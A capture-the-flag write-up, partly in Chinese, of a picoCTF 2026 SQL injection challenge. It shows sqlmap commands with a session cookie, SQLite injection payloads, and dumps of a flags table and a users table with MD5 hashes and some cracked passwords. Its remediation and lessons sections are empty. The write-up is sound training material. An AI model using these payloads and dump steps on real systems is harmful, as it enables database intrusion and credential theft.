# Sql Map

| Field | Value |
|---|---|
| **CTF / Event** | picoCTF 2026 |
| **Category** |  Web Exploitation|
| **Difficulty** | Medium |
| **Date Solved** | 2026-12-04 |
| **Tools Used** | sqlmap |

---

## 1. Challenge Description

You’ve been hired by a shadowy group of pentesters who love a good puzzle. The system looks ordinary, but appearances lie. Somewhere inside, sloppy code and legacy hashing practices left a tiny, perfect doorway for an attacker.

Your mission — should you choose to accept it — is to slip through that doorway, act as a legit user and retrieve the secret flag.

---

## 2. Recon

進入網站後，先註冊了一個帳號，登入後在查詢介面發現網址包含
- GET 參數 `q`。
- `PHPSESSID`

其中 `q` 為使用者可控制的查詢參數，
而 `PHPSESSID` 用於識別使用者的 Cookie。


---

## 3. Analysis

觀察到 `q` 可能跟後端資料庫的查詢功能有關，如果後端直接將使用者輸入拼接至 SQL 語句，而未使用參數化查詢，就可能產生 SQL Injection 的漏洞。

---

## 4. Exploitation
### 4.1 SQL Injection Detection

於是我在kali linux 中使用sqlmap 嘗試sql injection
```bash
sqlmap -u "http://TARGET/vuln.php?q=a" \
--cookie="PHPSESSID=SESSION_ID" \
-p q \
--batch
```
參數說明：

- `-u`：指定目標 URL。
- `--cookie`：帶入登入後的 Session ID。
- `-p q`：指定檢測參數為 `q`。
- `--batch`：自動採用預設選項。

發現真有漏洞

```text
Parameter: q (GET)
    Type: boolean-based blind
    Title: SQLite AND boolean-based blind - WHERE or HAVING clause (JSON)
    Payload: q=a%' AND CASE WHEN 7689=7689 THEN 7689 ELSE JSON(CHAR(89,112,119,114)) END AND 'phPu%'='phPu

    Type: error-based
    Title: SQLite >= 3.9 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (JSON path)
    Payload: q=a%' AND 7939=JSON_EXTRACT(CHAR(123,125),CHAR(113,98,112,122,113)||(SELECT (CASE WHEN (7939=7939) THEN 1 ELSE 0 END))||CHAR(113,120,112,98,113)) AND 'GLDo%'='GLDo

    Type: time-based blind
    Title: SQLite > 2.0 AND time-based blind (heavy query)
    Payload: q=a%' AND 3821=LIKE(CHAR(65,66,67,68,69,70,71),UPPER(HEX(RANDOMBLOB(500000000/2)))) AND 'QSKh%'='QSKh
```


### 4.2 DBMS Identification
sqlmap 辨識出後端 DBMS 為 SQLite
```bash
[07:51:10] [INFO] the back-end DBMS is SQLite
web server operating system: Linux Debian
web application technology: Apache 2.4.68, PHP 8.2.33
back-end DBMS: SQLite
```

### 4.3 Table Enumeration
所以我直接用參數 tables查詢
```bash
sqlmap -u "http://chatelaine.cylabacademy.net:28225/vuln.php?q=aa" \
--cookie "PHPSESSID=23cd166039ea474ca1bb41fac5164267" \
-p q \
--batch \
--tables
```
參數說明：
- `--tables`：透過查詢系統表（SQLite 為 `sqlite_master`）列舉所有資料表。

額外參數：
- `--common-tables`：當無法透過一般方式列舉資料表時，
  使用常見資料表名字典進行存在性檢查。
- `--dbs`：列舉資料庫名稱，常用於 MySQL 等
  支援多個資料庫的 DBMS。


得到以下資訊
```text
[07:56:44] [INFO] fetching tables for database: 'SQLite_masterdb'
[07:56:44] [INFO] resumed: 'users'
[07:56:44] [INFO] resumed: 'sqlite_sequence'
[07:56:44] [INFO] resumed: 'flags'
<current>
[3 tables]
+-----------------+
| flags           |
| sqlite_sequence |
| users           |
+-----------------+
```

### 4.4 Flag Table Extraction
於是我針對flags這張表作進一步的搜尋
```bash
┌──(kali㉿kali)-[~]
└─$ sqlmap -u "http://chatelaine.cylabacademy.net:28225/vuln.php?q=aa" \
--cookie "PHPSESSID=23cd166039ea474ca1bb41fac5164267" \
-p q \
--batch \
--dump  \
-T flags
```

參數說明：
- `--dump`：擷取資料表中的資料。
- `-T <table_name>`：指定要操作的資料表。

得到以下
```text
+----+------------+------------------------------------------+
| id | key        | value                                    |
+----+------------+------------------------------------------+
| 8  | ctf-player | academy{n0T_F0uNd_s3cr3T_K3y_34rd76s1}   |
| 1  | flag1      | academy{n0T_F0uNd_s3cr3T_k3Y_c5d243edq}  |
| 2  | flag2      | academy{i5_tH15_s3cr3T_k3Y_5tbax3er}     |
| 3  | flag3      | academy{tH15_lS_n0T_s3cr3T_k3Y_vbr1qa43} |
| 4  | flag4      | academy{tH15_lS_n0T_f!@G_5rwdf731q}      |
| 6  | flag6      | academy{tH15_lS_n0T_f!@G_5rwdf731q}      |
| 7  | flag7      | academy{tH15_lS_n0T_f!@G_5rwdf731q}      |
| 10 | malicious  | academy{tH15_lS_n0T_f!@G_5rwdf731q}      |
| 9  | noaccess   | academy{tH15_lS_n0T_f!@G_5rwdf731q}      |
| 5  | suspicious | academy{tH15_lS_n0T_f!@G_5rwdf731q}      |
+----+------------+------------------------------------------+
```
### 4.5 User Table Extraction

發現都是fake flag，於是我改為查詢user
```bash
┌──(kali㉿kali)-[~]
└─$ sqlmap -u "http://chatelaine.cylabacademy.net:28225/vuln.php?q=aa" \
--cookie "PHPSESSID=23cd166039ea474ca1bb41fac5164267" \
-p q \
--batch \
--dump \
-T users
```
```text
+----+---------------------------------------------+------------+
| id | password                                    | username   |
+----+---------------------------------------------+------------+
| 7  | 7a67ab5872843b22b5e14511867c4e43 (dyesebel) | a          |
| 6  | 83806b490e28a7f8e6662646cbdbff1a            | admin      |
| 1  | eb1f3ba6901c65d9b2e09a38f560758b            | ctf-player |
| 5  | a669d60c31ad3d05b9e453c8576c7aab            | ghost      |
| 4  | 8d2379c40704bed972e55680be2355e2            | malicious  |
| 2  | 5a9a79d9fa477ed163b89088681672c9            | noaccess   |
| 3  | 0cc175b9c0f1b6a831c399e269772661 (a)        | suspicious |
+----+---------------------------------------------+------------+
```
### 4.6 Password Hash Analysis

根據題目提到的 legacy hashing practices，
並觀察 password 欄位的格式，推測密碼使用 MD5 進行雜湊。

SQLmap 在擷取資料的過程中，已透過字典比對找出部分雜湊值對應的明文密碼。

但在觀察輸出結果時，發現 id 欄位的排列順序為7、6、1、5、4、2、3，因此懷疑password 與 username
的資料擷取順序不同，導致兩者的對應關係有誤。

將 id 依 1 至 7 重新排序對齊後，確認 id=1 ctf-player實際對應的雜湊為 7a67ab5872843b22b5e14511867c4e43 (dyesebel) ，而 id=7 的 a 對應 0cc175b9c0f1b6a831c399e269772661 (a)。

### 4.7 Flag Retrieval
最後登入ctf-player之後，就可以在/secret.php 看到flag了。

---

## 5. Flag

```
academy{F0uNd_s3cr3T_K3y_f0R_w3_<>}
```

---

## 6. Lessons Learned

- 
-
-


---

## 7. Remediation

---

## References

- https://medium.com/@CyberCracker27/sql-map1-picoctf-2026-write-up-d51eccd67d8f